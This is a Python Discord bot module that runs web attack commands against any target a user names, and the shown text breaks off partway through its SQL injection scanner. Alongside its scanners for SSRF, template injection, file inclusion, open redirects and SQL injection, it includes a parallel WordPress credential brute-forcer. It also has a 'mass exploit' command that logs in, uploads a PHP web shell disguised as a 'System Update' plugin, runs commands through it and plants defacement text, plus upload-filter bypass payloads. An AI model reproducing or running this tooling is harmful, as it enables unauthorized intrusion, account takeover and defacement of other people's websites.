import discord
from discord import app_commands
from discord.ext import commands

class VulnScan(commands.Cog):
    def __init__(self, bot):
        self.bot = bot

    @app_commands.command(name="nuclei", description="Run a nuclei vulnerability scan on a target")
    @app_commands.describe(target="The target URL or domain", threads="Number of threads (default 50, max 1000)")
    async def nuclei(self, interaction: discord.Interaction, target: str, threads: int = 50):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        threads = min(max(threads, 1), 1000)
        cmd = f"nuclei -u \"{target}\" -severity critical,high,medium -silent -nc -c {threads}"
        await utils.run_smart_command(interaction, f"🧨 Nuclei Scan ({threads} threads): {target}", cmd)

    @app_commands.command(name="scan_ssrf", description="Test endpoint for SSRF metadata extraction")
    @app_commands.describe(url="The target URL containing a parameter")
    async def scan_ssrf(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return
            
        # Example using curl to probe common metadata IP
        cmd = f"curl -s -L \"{url}\" --max-time 10 | grep -E 'ami-id|instance-id|latest/meta-data'"
        await utils.run_smart_command(interaction, f"🔗 SSRF Scan: {url}", cmd)

    @app_commands.command(name="scan_ssti", description="Inject math payloads to detect SSTI")
    @app_commands.describe(url="The target URL")
    async def scan_ssti(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        # Simple injection test
        cmd = f"curl -s -G \"{url}\" --data-urlencode 'q={{{{7*7}}}}' | grep '49'"
        await utils.run_smart_command(interaction, f"🧪 SSTI Scan: {url}", cmd)

    @app_commands.command(name="hunt_rce", description="Automated RCE hunter using common shell and template probes")
    @app_commands.describe(url="The target URL to test", test_cmd="Command to run if shell injection is found (default: id)")
    async def hunt_rce(self, interaction: discord.Interaction, url: str, test_cmd: str = "id"):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        # Multi-stage RCE probe
        # 1. Shell Injection Probes (Testing with user-provided command)
        # 2. Template Injection Probes
        # 3. Server Header Analysis
        
        # Determine success pattern for the test_cmd
        # If default id, look for uid=. Otherwise look for any non-empty output.
        success_grep = "uid=|gid=|groups=" if test_cmd == "id" else "."
        
        hunt_cmd = (
            f"echo '🔍 Testing Shell Injection with `{test_cmd}`...' && "
            f"res=$(curl -s -G \"{url}\" --data-urlencode 'cmd=;{test_cmd}' --data-urlencode 'exec=|{test_cmd}' --data-urlencode 'run=`{test_cmd}`' | grep -E \"{success_grep}\" | head -n 5); "
            f"if [ -n \"$res\" ]; then echo \"[!] SUCCESS: Shell Injection Found! | Output: $res\"; echo \"[+] Success: RCE Vulnerable\"; else echo \"[-] No direct shell reflection\"; fi && "
            f"echo '🧪 Testing Template Injection...' && "
            f"(curl -s -G \"{url}\" --data-urlencode 'q={{{{7*7}}}}' --data-urlencode 'id=${{7*7}}' | grep '49') || echo '[-] No SSTI reflection' && "
            f"echo '📡 Checking Server Headers...' && "
            f"curl -s -I \"{url}\" | grep -E 'Server:|X-Powered-By:'"
        )
        
        await utils.run_smart_command(interaction, f"💀 RCE Hunter: {url}", hunt_cmd)

    @app_commands.command(name="wp_hunt", description="Advanced WordPress security scanner (Recon + Vuln Scan)")
    @app_commands.describe(url="The target WordPress URL", threads="Number of threads for Nuclei (default 50, max 1000)")
    async def wp_hunt(self, interaction: discord.Interaction, url: str, threads: int = 50):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        # Ensure URL starts with http/https
        if not url.startswith(('http://', 'https://')):
            url = f"https://{url}"
        
        # Strip trailing slash for consistency
        url = url.rstrip('/')

        threads = min(max(threads, 1), 1000)
        # WordPress Hunting Pipeline
        # 1. Detect WP & Version
        # 2. Check XML-RPC & JSON API
        # 3. Nuclei WordPress Scan
        wp_cmd = (
            f"echo '🔍 Detecting WordPress Version...' && "
            f"curl -s \"{url}\" | grep -E 'wp-content|wp-includes' > /dev/null && "
            f"(curl -s \"{url}/feed/\" | grep -i generator | head -n 1 || curl -s \"{url}\" | grep 'ver=' | head -n 5) && "
            f"echo '📂 Checking Critical Files...' && "
            f"for path in wp-json xmlrpc.php wp-login.php wp-config.php.bak; do "
            f"  code=$(curl -s -o /dev/null -w '%{{http_code}}' \"{url}/$path\"); "
            f"  echo \"[!] /$path - HTTP $code\"; "
            f"done && "
            f"echo '🧨 Running Nuclei WordPress Templates ({threads} threads)...' && "
            f"nuclei -u \"{url}\" -itags wordpress -severity critical,high,medium -silent -nc -c {threads}"
        )
        
        await utils.run_smart_command(interaction, f"📝 WP Hunter: {url}", wp_cmd)

    @app_commands.command(name="wp_brute_list", description="Parallel WordPress credential checker from a file list")
    @app_commands.describe(file="The .txt file with 'url user:pass' list", threads="Number of threads (default 50, max 1000)")
    async def wp_brute_list(self, interaction: discord.Interaction, file: discord.Attachment, threads: int = 50):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        if not file.filename.endswith('.txt'):
            await interaction.response.send_message("Error: Please upload a .txt file for the credentials.")
            return

        threads = min(max(threads, 1), 1000)
        content = await file.read()
        with open("wp_creds_brute.txt", "wb") as f:
            f.write(content)

        # Implementation parsing 'url user:pass' from the file
        brute_cmd = (
            f"echo '🔱 Starting Elite WP Brute-forcer...' && "
            f"cat wp_creds_brute.txt | xargs -d '\\n' -n 1 -P {threads} bash -c ' "
            f"line=\"$0\"; [ -z \"$line\" ] && exit 0; "
            f"read -r raw_url creds <<< \"$line\"; "
            f"[ -z \"$raw_url\" ] || [ -z \"$creds\" ] && exit 0; "
            f"case \"$raw_url\" in http*) url=\"$raw_url\" ;; *) url=\"https://$raw_url\" ;; esac; "
            f"url=\"${{url%/}}\"; "
            f"if [[ \"$url\" == *\"/wp-login.php\" ]]; then url=\"${{url%/wp-login.php}}\"; fi; "
            f"user=$(echo \"$creds\" | cut -d: -f1); pass=$(echo \"$creds\" | cut -d: -f2-); "
            f"res=$(curl -s -L -d \"log=$user&pwd=$pass&wp-submit=Log+In\" \"$url/wp-login.php\" -o /dev/null -w \"%%{{url_effective}}\"); "
            f"if echo \"$res\" | grep -q \"wp-admin\"; then "
            f"  echo \"[!] SUCCESS: Found valid credentials for $url -> $user:$pass\"; "
            f"  echo \"[+] Success: $url $user:$pass\"; "
            f"fi' && "
            f"rm wp_creds_brute.txt"
        )
        
        await utils.run_smart_command(interaction, "🔑 WP Brute List", brute_cmd)

    @app_commands.command(name="wp_def", description="Mass exploit WordPress sites: Login -> Upload Shell Plugin -> Deface")
    @app_commands.describe(file="The .txt file with 'url user:pass'", shell_php="The PHP code for your shell (default: system shell)", deface_txt="Your defacement text for proof.txt (default: Omni-Bot Pro)", test_cmd="Command to run for RCE proof (default: whoami)", threads="Parallel processes (default 20, max 1000)")
    async def wp_def(self, interaction: discord.Interaction, file: discord.Attachment, shell_php: str = "<?php system($_GET['cmd']); ?>", deface_txt: str = "Hacked by Omni-Bot Pro", test_cmd: str = "whoami", threads: int = 20):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        if not file.filename.endswith('.txt'):
            await interaction.response.send_message("Error: Please upload a .txt file for the list.")
            return

        threads = min(max(threads, 1), 1000)
        content = await file.read()
        
        # Pre-process content to ensure URLs in the file are also sanitized if possible, 
        # but here we'll focus on the tool logic.
        with open("wp_targets_def.txt", "wb") as f:
            f.write(content)

        # Complex exploitation chain using Plugin Upload vector
        def_cmd = (
            f"echo '🔱 Initializing Elite WordPress Exploiter...' && "
            f"cat wp_targets_def.txt | xargs -d '\\n' -n 1 -P {threads} bash -c '"
            f"line=\"$0\"; [ -z \"$line\" ] && exit 0; "
            f"read -r raw_url creds <<< \"$line\"; "
            f"[ -z \"$raw_url\" ] || [ -z \"$creds\" ] && exit 0; "
            # Sanitize URL from file
            f"case \"$raw_url\" in http*) url=\"$raw_url\" ;; *) url=\"https://$raw_url\" ;; esac; "
            f"url=\"${{url%/}}\"; "
            f"user=$(echo \"$creds\" | cut -d: -f1); pass=$(echo \"$creds\" | cut -d: -f2-); "
            f"base_url=\"$url\"; login_url=\"$base_url/wp-login.php\"; "
            f"tid=$RANDOM; cookie=\"cookies_$tid.txt\"; zip_file=\"payload_$tid.zip\"; "
            f"echo \"[~] Attacking $url...\"; "
            # 1. Login
            f"res=$(curl -s -L -c \"$cookie\" -d \"log=$user&pwd=$pass&wp-submit=Log+In\" \"$login_url\" -o /dev/null -w \"%%{{url_effective}}\"); "
            f"if ! echo \"$res\" | grep -q \"wp-admin\"; then echo \"[-] Login Failed: $url\"; rm -f \"$cookie\"; exit 0; fi; "
            f"echo \"[+] Logged in: $url\"; "
            # 2. Get Nonce from Plugin Upload page
            f"plugin_page=\"$base_url/wp-admin/plugin-install.php?tab=upload\"; "
            f"nonce=$(curl -s -b \"$cookie\" \"$plugin_page\" | grep -oE \"_wpnonce=[a-z0-9]+\" | head -n 1 | cut -d= -f2); "
            f"if [ -z \"$nonce\" ]; then "
            # Try alternate nonce extraction if first fails
            f"nonce=$(curl -s -b \"$cookie\" \"$plugin_page\" | grep -oE \"\\\"_wpnonce\\\":\\\"[a-z0-9]+\\\"\" | head -n 1 | cut -d: -f2 | tr -d \\\" ); "
            f"fi; "
            f"if [ -z \"$nonce\" ]; then echo \"[-] Failed to get Nonce: $url\"; rm -f \"$cookie\"; exit 0; fi; "
            # 3. Create Plugin Zip
            f"mkdir -p \"payload_$tid\"; "
            f"echo -e \"<?php\\n/*\\nPlugin Name: System Update\\nVersion: 1.0\\n*/\\n{shell_php}\" > \"payload_$tid/shell.php\"; "
            f"echo \"{deface_txt}\" > \"payload_$tid/proof.txt\"; "
            f"cd \"payload_$tid\" && zip -r \"../$zip_file\" . >/dev/null && cd ..; "
            # 4. Upload Plugin
            f"upload_url=\"$base_url/wp-admin/update.php?action=upload-plugin\"; "
            f"curl -s -b \"$cookie\" -F \"_wpnonce=$nonce\" -F \"pluginzip=@$zip_file;type=application/zip\" -F \"install-plugin-submit=Install Now\" \"$upload_url\" > /dev/null; "
            # 5. Verify Shell & Defacement
            f"shell_url=\"$base_url/wp-content/plugins/payload_$tid/shell.php\"; "
            f"proof_url=\"$base_url/wp-content/plugins/payload_$tid/proof.txt\"; "
            f"rce_output=$(curl -s \"$shell_url?cmd={test_cmd}\"); "
            f"if [ -n \"$rce_output\" ]; then "
            f"  echo \"[!] SUCCESS: RCE at $shell_url | {test_cmd}: $rce_output\"; "
            f"  echo \"[!] SUCCESS: Proof at $proof_url\"; "
            f"  echo \"[+] Success: $url Exploited\"; "
            f"else "
            f"  echo \"[-] Failed to verify RCE at $url (No output)\"; "
            f"fi; "
            # Cleanup
            f"rm -rf \"$cookie\" \"$zip_file\" \"payload_$tid\"' && "
            f"rm wp_targets_def.txt"
        )

        await utils.run_smart_command(interaction, f"🔱 Elite WP Exploiter ({threads} threads): {file.filename}", def_cmd)

    @app_commands.command(name="hunt_upload", description="Test file upload for RCE/Bypass (Magic Bytes, Extensions, MIME, XSS)")
    @app_commands.describe(url="The upload endpoint URL")
    async def hunt_upload(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        # Upgraded File Upload Hunting Logic
        # Tests: Extension Bypasses, Content-Type Spoofing, Magic Bytes, Stored XSS
        
        upload_cmd = (
            f"echo '🔎 Identifying file parameter...' && "
            f"param=$(curl -s \"{url}\" | grep -oE 'type=\"file\" name=\"[^\"]+\"' | cut -d'\"' -f4 | head -n 1 || echo \"file\") && "
            f"echo \"[!] Using parameter: $param\" && "
            f"echo '🚀 Creating Payloads...' && "
            f"php_p='<?php echo 7*7; ?>' && aspx_p='<%@ Page Language=\"C#\" %> <% Response.Write(7*7); %>' && "
            f"jsp_p='<%= 7*7 %>' && svg_p='<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"/>' && "
            f"html_p='<script>alert(1)</script>' && "
            f"echo \"$php_p\" > t.php && echo \"$aspx_p\" > t.aspx && echo \"$jsp_p\" > t.jsp && "
            f"echo \"$svg_p\" > t.svg && echo \"$html_p\" > t.html && "
            f"printf '\\xff\\xd8\\xff\\xe0\\x00\\x10JFIF\\x00\\x01\\x01\\x01\\x00H\\x00H\\x00\\x00'\"$php_p\" > t_magic.php && "
            f"printf '\\x89PNG\\r\\n\\x1a\\n\\x00\\x00\\x00\\rIHDR\\x00\\x00\\x00\\x01\\x00\\x00\\x00\\x01\\x08\\x02\\x00\\x00\\x00\\x90w4\\xde'\"$php_p\" > t_png.php && "
            f"printf 'GIF89a;'\"$php_p\" > t_gif.php && "
            f"echo '🚀 Testing PHP Extension Bypasses...' && "
            f"for ext in php php5 phtml pHp php.jpg \"php%00.jpg\" \"php%20\"; do "
            f"  cp t.php \"test.$ext\"; "
            f"  curl -s -F \"$param=@test.$ext\" \"{url}\" | grep -iE \"uploaded|success|49\" >/dev/null && echo \"[+] Success: test.$ext\" || echo \"[-] Failed: test.$ext\"; "
            f"done && "
            f"echo '🚀 Testing ASPX Extension Bypasses...' && "
            f"for ext in aspx ashx aSpX aspx.jpg; do "
            f"  cp t.aspx \"test.$ext\"; "
            f"  curl -s -F \"$param=@test.$ext\" \"{url}\" | grep -iE \"uploaded|success|49\" >/dev/null && echo \"[+] Success: test.$ext\" || echo \"[-] Failed: test.$ext\"; "
            f"done && "
            f"echo '🚀 Testing JSP Extension Bypasses...' && "
            f"for ext in jsp jspx jSp jsp.jpg; do "
            f"  cp t.jsp \"test.$ext\"; "
            f"  curl -s -F \"$param=@test.$ext\" \"{url}\" | grep -iE \"uploaded|success|49\" >/dev/null && echo \"[+] Success: test.$ext\" || echo \"[-] Failed: test.$ext\"; "
            f"done && "
            f"echo '🚀 Testing MIME Spoofing (image/jpeg)...' && "
            f"curl -s -F \"$param=@t.php;type=image/jpeg\" \"{url}\" | grep -iE \"uploaded|success|49\" >/dev/null && echo \"[+] Success: MIME Spoofing\" || echo \"[-] Failed: MIME Spoofing\" && "
            f"echo '🚀 Testing Magic Byte Bypasses...' && "
            f"curl -s -F \"$param=@t_magic.php\" \"{url}\" | grep -iE \"uploaded|success|49\" >/dev/null && echo \"[+] Success: JPEG Magic Bytes\" || echo \"[-] Failed: JPEG Magic Bytes\" && "
            f"curl -s -F \"$param=@t_png.php\" \"{url}\" | grep -iE \"uploaded|success|49\" >/dev/null && echo \"[+] Success: PNG Magic Bytes\" || echo \"[-] Failed: PNG Magic Bytes\" && "
            f"curl -s -F \"$param=@t_gif.php\" \"{url}\" | grep -iE \"uploaded|success|49\" >/dev/null && echo \"[+] Success: GIF Magic Bytes\" || echo \"[-] Failed: GIF Magic Bytes\" && "
            f"echo '🚀 Testing XSS via File Upload...' && "
            f"curl -s -F \"$param=@t.svg\" \"{url}\" | grep -iE \"uploaded|success\" >/dev/null && echo \"[+] Success: SVG Upload (Stored XSS Potential)\" || echo \"[-] Failed: SVG Upload\" && "
            f"curl -s -F \"$param=@t.html\" \"{url}\" | grep -iE \"uploaded|success\" >/dev/null && echo \"[+] Success: HTML Upload (Stored XSS Potential)\" || echo \"[-] Failed: HTML Upload\" && "
            f"rm t.* test.* t_* 2>/dev/null || true"
        )
        
        await utils.run_smart_command(interaction, f"📤 Upload Hunter: {url}", upload_cmd)

    @app_commands.command(name="hunt_redirect", description="Scan for Open Redirect vulnerabilities using common parameters and bypasses")
    @app_commands.describe(url="The target URL to scan (e.g., target.com/login?url=/)")
    async def hunt_redirect(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        # Open Redirect Hunting Logic
        # 1. Identify redirect parameters
        # 2. Test various bypasses (//, \/, @, etc.)
        # 3. Check Location header in response
        
        redirect_cmd = (
            f"echo '🕵️ Analyzing URL for redirect parameters: {url}...' && "
            f"params=$(echo \"{url}\" | grep -oE '[a-zA-Z0-9_-]+=[^&]+' | cut -d= -f1) && "
            f"if [ -z \"$params\" ]; then "
            f"  echo \"[-] No parameters found in URL. Testing common ones: redirect, url, next, dest, return, out...\"; "
            f"  params=\"redirect url next dest return out\"; "
            f"  case \"{url}\" in *\"?\"*) base_url=\"{url}&\" ;; *) base_url=\"{url}?\" ;; esac; "
            f"else "
            f"  base_url=$(echo \"{url}\" | sed \"s/$params=[^&]*//\"); "
            f"fi && "
            f"for p in $params; do "
            f"  echo \"[~] Fuzzing parameter: $p\"; "
            f"  for payload in \"//google.com\" \"\\\\/google.com\" \"https:google.com\" \"@google.com\" \"//google.com/%2f..\" \"/\\\\google.com\"; do "
            f"    test_url=\"${{base_url}}${{p}}=${{payload}}\"; "
            f"    loc=$(curl -s -I \"$test_url\" | grep -i '^Location:' | cut -d' ' -f2 | tr -d '\\r'); "
            f"    if echo \"$loc\" | grep -q \"google.com\"; then "
            f"      echo \"[!] SUCCESS: Open Redirect found for $p! | Payload: $payload | Location: $loc\"; "
            f"      echo \"[+] Success: $url is Vulnerable\"; "
            f"    else "
            f"      echo \"[-] Failed: $p with $payload\"; "
            f"    fi; "
            f"  done; "
            f"done"
        )
        
        await utils.run_smart_command(interaction, f"🔗 Redirect Hunter: {url}", redirect_cmd)

    @app_commands.command(name="hunt_lfi", description="Scan for Local File Inclusion (LFI) and Path Traversal vulnerabilities")
    @app_commands.describe(url="The target URL to scan (e.g., target.com/view?file=test.txt)")
    async def hunt_lfi(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        # LFI Hunting Logic
        # 1. Identify parameters
        # 2. Test LFI payloads (/etc/passwd, win.ini, etc.)
        # 3. Check response for patterns
        
        lfi_cmd = (
            f"echo '🕵️ Analyzing URL for LFI parameters: {url}...' && "
            f"params=$(echo \"{url}\" | grep -oE '[a-zA-Z0-9_-]+=[^&]+' | cut -d= -f1) && "
            f"if [ -z \"$params\" ]; then "
            f"  echo \"[-] No parameters found in URL. Testing common ones: file, page, path, view, read...\"; "
            f"  params=\"file page path view read\"; "
            f"  case \"{url}\" in *\"?\"*) base_url=\"{url}&\" ;; *) base_url=\"{url}?\" ;; esac; "
            f"else "
            f"  base_url=$(echo \"{url}\" | sed \"s/$params=[^&]*//\"); "
            f"fi && "
            f"for p in $params; do "
            f"  echo \"[~] Fuzzing parameter: $p\"; "
            f"  for payload in \"/etc/passwd\" \"../../../../etc/passwd\" \"..%2f..%2f..%2f..%2fetc%2fpasswd\" \"C:\\\\Windows\\\\win.ini\" \"../../../../Windows/win.ini\"; do "
            f"    test_url=\"${{base_url}}${{p}}=${{payload}}\"; "
            f"    res=$(curl -s -L \"$test_url\"); "
            f"    if echo \"$res\" | grep -qE \"root:x:0:0:|\\[extensions\\]\"; then "
            f"      echo \"[!] SUCCESS: LFI Found for $p! | Payload: $payload\"; "
            f"      echo \"[+] Success: $url is Vulnerable\"; "
            f"      echo \"[!] Response Snippet: $(echo \"$res\" | grep -E \"root:x:0:0:|\\[extensions\\]\" | head -n 1)\"; "
            f"    else "
            f"      echo \"[-] Failed: $p with $payload\"; "
            f"    fi; "
            f"  done; "
            f"done"
        )
        
        await utils.run_smart_command(interaction, f"📂 LFI Hunter: {url}", lfi_cmd)

    @app_commands.command(name="hunt_cors", description="Scan for CORS misconfigurations (Origin reflection & credentials)")
    @app_commands.describe(url="The target URL to scan")
    async def hunt_cors(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        # CORS Hunting Logic
        # 1. Send Origin: https://evil.com
        # 2. Check if reflected in Access-Control-Allow-Origin
        # 3. Check for Access-Control-Allow-Credentials: true
        
        cors_cmd = (
            f"echo '🕵️ Testing CORS for {url}...' && "
            f"res=$(curl -s -I -H \"Origin: https://evil.com\" \"{url}\"); "
            f"allow_origin=$(echo \"$res\" | grep -i '^Access-Control-Allow-Origin:' | cut -d' ' -f2 | tr -d '\\r'); "
            f"allow_creds=$(echo \"$res\" | grep -i '^Access-Control-Allow-Credentials:' | cut -d' ' -f2 | tr -d '\\r'); "
            f"if [ \"$allow_origin\" == \"https://evil.com\" ]; then "
            f"  echo \"[!] SUCCESS: CORS Misconfiguration (Reflected Origin): https://evil.com\"; "
            f"  if [ \"$allow_creds\" == \"true\" ]; then "
            f"    echo \"[!] CRITICAL: CORS Misconfiguration with Credentials allowed!\"; "
            f"    echo \"[+] Success: High Impact CORS found\"; "
            f"  else "
            f"    echo \"[+] Success: CORS Reflected Origin found\"; "
            f"  fi; "
            f"else "
            f"  echo \"[-] No CORS reflection found for https://evil.com\"; "
            f"fi"
        )
        
        await utils.run_smart_command(interaction, f"🛡️ CORS Hunter: {url}", cors_cmd)

    @app_commands.command(name="hunt_idor", description="Test parameters for IDOR by swapping IDs and checking response diffs")
    @app_commands.describe(url="The target URL with parameters (e.g., target.com/api/user?id=1)")
    async def hunt_idor(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        # IDOR Hunting Logic
        # 1. Identify numeric parameters
        # 2. Test adjacent IDs (id-1, id+1) and common IDs (0, 1)
        # 3. Show length differences
        idor_cmd = (
            f"echo '🕵️ Analyzing URL: {url}...' && "
            f"param_val=$(echo \"{url}\" | grep -oE '[a-zA-Z0-9_-]+=[0-9]+' | head -n 1) && "
            f"if [ -z \"$param_val\" ]; then echo \"[-] No numeric parameters found to fuzz.\"; exit 1; fi && "
            f"param=$(echo $param_val | cut -d= -f1) && "
            f"val=$(echo $param_val | cut -d= -f2) && "
            f"base_url=$(echo \"{url}\" | sed \"s/$param_val//\") && "
            f"echo \"[!] Fuzzing parameter: $param (Current value: $val)\" && "
            f"echo '--- [IDOR Probes] ---' && "
            f"for offset in -1 1 0 100; do "
            f"  test_val=$((val + offset)); "
            f"  [ $test_val -lt 0 ] && test_val=0; "
            f"  test_url=\"${{base_url}}${{param}}=${{test_val}}\"; "
            f"  len=$(curl -s -L \"$test_url\" | wc -c); "
            f"  echo \"[?] ID=$test_val | Length: $len | URL: $test_url\"; "
            f"done"
        )
        
        await utils.run_smart_command(interaction, f"🔓 IDOR Hunter: {url}", idor_cmd)

    @app_commands.command(name="hunt_viewstate", description="Scan for ASP.NET ViewState & Deserialization indicators")
    @app_commands.describe(url="The target ASP.NET URL")
    async def hunt_viewstate(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        # ViewState Hunting Logic
        # 1. Detect __VIEWSTATE and related fields
        # 2. Analyze for potential Deserialization (MAC/Encryption check)
        # 3. Check for specific ASP.NET headers
        
        viewstate_cmd = (
            f"echo '🕵️ Probing for ASP.NET indicators: {url}...' && "
            f"res=$(curl -s -L \"{url}\"); "
            f"vs=$(echo \"$res\" | grep -oE 'id=\"__VIEWSTATE\" value=\"[^\"]+\"' | cut -d'\"' -f4); "
            f"vsg=$(echo \"$res\" | grep -oE 'id=\"__VIEWSTATEGENERATOR\" value=\"[^\"]+\"' | cut -d'\"' -f4); "
            f"ev=$(echo \"$res\" | grep -oE 'id=\"__EVENTVALIDATION\" value=\"[^\"]+\"' | cut -d'\"' -f4); "
            
            f"if [ -n \"$vs\" ]; then "
            f"  echo \"[!] SUCCESS: __VIEWSTATE found (Length: ${{#vs}})\"; "
            f"  echo \"[~] __VIEWSTATE: $(echo \"$vs\" | cut -c1-50)...\"; "
            f"  [ -n \"$vsg\" ] && echo \"[!] __VIEWSTATEGENERATOR found: $vsg\"; "
            f"  [ -n \"$ev\" ] && echo \"[!] __EVENTVALIDATION found: $ev\"; "
            
            # Basic analysis: If it looks too short, it might be unprotected or just simple.
            # Real analysis usually requires decoding the base64 and checking the trailer.
            f"  echo \"[~] Decoding ViewState (Base64)...\"; "
            f"  decoded=$(echo \"$vs\" | base64 -d 2>/dev/null); "
            f"  if echo \"$decoded\" | grep -qE \"[^\\x00-\\x7F]\"; then "
            f"    echo \"[!] ViewState contains binary data - Potential Deserialization Target\"; "
            f"    echo \"[+] Success: ASP.NET ViewState Target Found\"; "
            f"  fi; "
            f"else "
            f"  echo \"[-] No __VIEWSTATE found on this page.\"; "
            f"fi && "
            
            f"echo '📡 Checking ASP.NET Headers...' && "
            f"curl -s -I \"{url}\" | grep -iE 'X-AspNet|X-Powered-By: ASP.NET' || echo \"[-] No specific ASP.NET headers.\""
        )
        
        await utils.run_smart_command(interaction, f"🛡️ ViewState Hunter: {url}", viewstate_cmd)

    @app_commands.command(name="hunt_aspnet_config", description="Deep probe for sensitive ASP.NET files (web.config, trace.axd, elmah.axd)")
    @app_commands.describe(url="The base ASP.NET URL")
    async def hunt_aspnet_config(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        # Ensure URL is clean
        url = url.split('?')[0].rstrip('/')
        
        config_cmd = (
            f"echo '🕵️ Probing for sensitive ASP.NET endpoints on {url}...' && "
            f"for path in web.config web.config.bak web.config.old trace.axd elmah.axd admin.aspx login.aspx config.aspx; do "
            f"  code=$(curl -s -o /dev/null -w '%{{http_code}}' \"{url}/$path\"); "
            f"  if [ \"$code\" == \"200\" ]; then "
            f"    echo \"[!] SUCCESS: /$path found (HTTP $code)!\"; "
            f"    [ \"$path\" == \"web.config\" ] && echo \"[!] CRITICAL: web.config is reachable! Check for machineKey.\"; "
            f"  elif [ \"$code\" == \"403\" ]; then "
            f"    echo \"[~] /$path - Forbidden (HTTP $code)\"; "
            f"  else "
            f"    echo \"[-] /$path - HTTP $code\"; "
            f"  fi; "
            f"done && "
            f"echo '📡 Checking for Debug Mode...' && "
            f"curl -s -I -X DEBUG \"{url}\" | grep -i 'X-AspNet-Version' || echo \"[-] Debug mode not explicitly found via headers.\""
        )
        
        await utils.run_smart_command(interaction, f"🛡️ ASP.NET Config Hunter: {url}", config_cmd)

    @app_commands.command(name="hunt_sqli", description="Elite SQLi scanner (Error, Boolean, Time, NoSQL, Headers)")
    @app_commands.describe(url="The target URL to scan", threads="Number of threads (default 50, max 1000)")
    async def hunt_sqli(self, interaction: discord.Interaction, url: str, threads: int = 50):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        threads = min(max(threads, 1), 1000)
        
        # Comprehensive SQLi Hunting Pipeline
        sqli_cmd = (
            f"echo '🛰️ Phase 1: Nuclei SQLi & NoSQLi Templates...' && "
            f"nuclei -u \"{url}\" -itags sqli,nosqli -severity critical,high,medium -silent -nc -c {threads} && "
            f"echo '🕵️ Phase 2: Parameter & Header Probing...' && "
            f"params=$(echo \"{url}\" | grep -oE '[a-zA-Z0-9_-]+=[^&]+' | cut -d= -f1); "
            f"if [ -z \"$params\" ]; then echo \"[-] No URL parameters found, focusing on headers.\"; fi; "
            
            # Function to test a target (parameter or header)
            f"test_sqli() {{ "
            f"  local type=\"$1\"; local target=\"$2\"; "
            f"  echo \"[~] Testing $type: $target\"; "
            
            # 1. Error Probes (Expanded)
            f"  res=$(curl -s -G \"{url}\" --data-urlencode \"$target='\\\"\" 2>&1); "
            f"  if echo \"$res\" | grep -qiE \"sql|mysql|postgresql|sqlite|mssql|oracle|odbc|oledb|driver|syntax|warning|fatal|unknown column|division by zero\"; then "
            f"    echo \"[!] SUCCESS: Error-based SQLi found in $target ($type)!\"; "
            f"    echo \"[+] Success: $target vulnerable to Error-based\"; "
            f"  fi; "
            
            # 2. Boolean Probes (Differential Analysis)
            f"  l1=$(curl -s -G \"{url}\" --data-urlencode \"$target=1 AND 1=1\" | wc -c); "
            f"  l2=$(curl -s -G \"{url}\" --data-urlencode \"$target=1 AND 1=2\" | wc -c); "
            f"  if [ \"$l1\" -ne \"$l2\" ] && [ \"$l1\" -gt 0 ] && [ \"$l2\" -gt 0 ]; then "
            f"    echo \"[!] SUCCESS: Boolean-based SQLi found in $target ($type)! (Diff: $l1 vs $l2)\"; "
            f"    echo \"[+] Success: $target vulnerable to Boolean-based\"; "
            f"  fi; "
            
            # 3. Time Probes (Engine Specific)
            # MySQL / MariaDB
            f"  t=$(curl -o /dev/null -s -w \"%%{{time_total}}\" -G \"{url}\" --data-urlencode \"$target=1 AND SLEEP(5)\"); "
            f"  if awk \"BEGIN {{exit !($t > 4.5)}}\"; then echo \"[!] SUCCESS: MySQL Time SQLi in $target!\"; echo \"[+] Success: MySQL Time\"; fi; "
            # PostgreSQL
            f"  t=$(curl -o /dev/null -s -w \"%%{{time_total}}\" -G \"{url}\" --data-urlencode \"$target=1; SELECT pg_sleep(5)\"); "
            f"  if awk \"BEGIN {{exit !($t > 4.5)}}\"; then echo \"[!] SUCCESS: Postgres Time SQLi in $target!\"; echo \"[+] Success: Postgres Time\"; fi; "
            # MSSQL
            f"  t=$(curl -o /dev/null -s -w \"%%{{time_total}}\" -G \"{url}\" --data-urlencode \"$target=1; WAITFOR DELAY '0:0:5'\"); "
            f"  if awk \"BEGIN {{exit !($t > 4.5)}}\"; then echo \"[!] SUCCESS: MSSQL Time SQLi in $target!\"; echo \"[+] Success: MSSQL Time\"; fi; "
            
            f"}}; "
            
            # Run tests on parameters
            f"for p in $params; do test_sqli \"PARAM\" \"$p\"; done; "
            
            # Header Injection (Direct probing via curl headers)
            f"echo '🕵️ Testing Header Injection (User-Agent, Referer)...' && "
            f"for header in \"User-Agent\" \"Referer\" \"X-Forwarded-For\"; do "
            f"  res=$(curl -s -H \"$header: ' OR 1=1 --\" \"{url}\" 2>&1); "
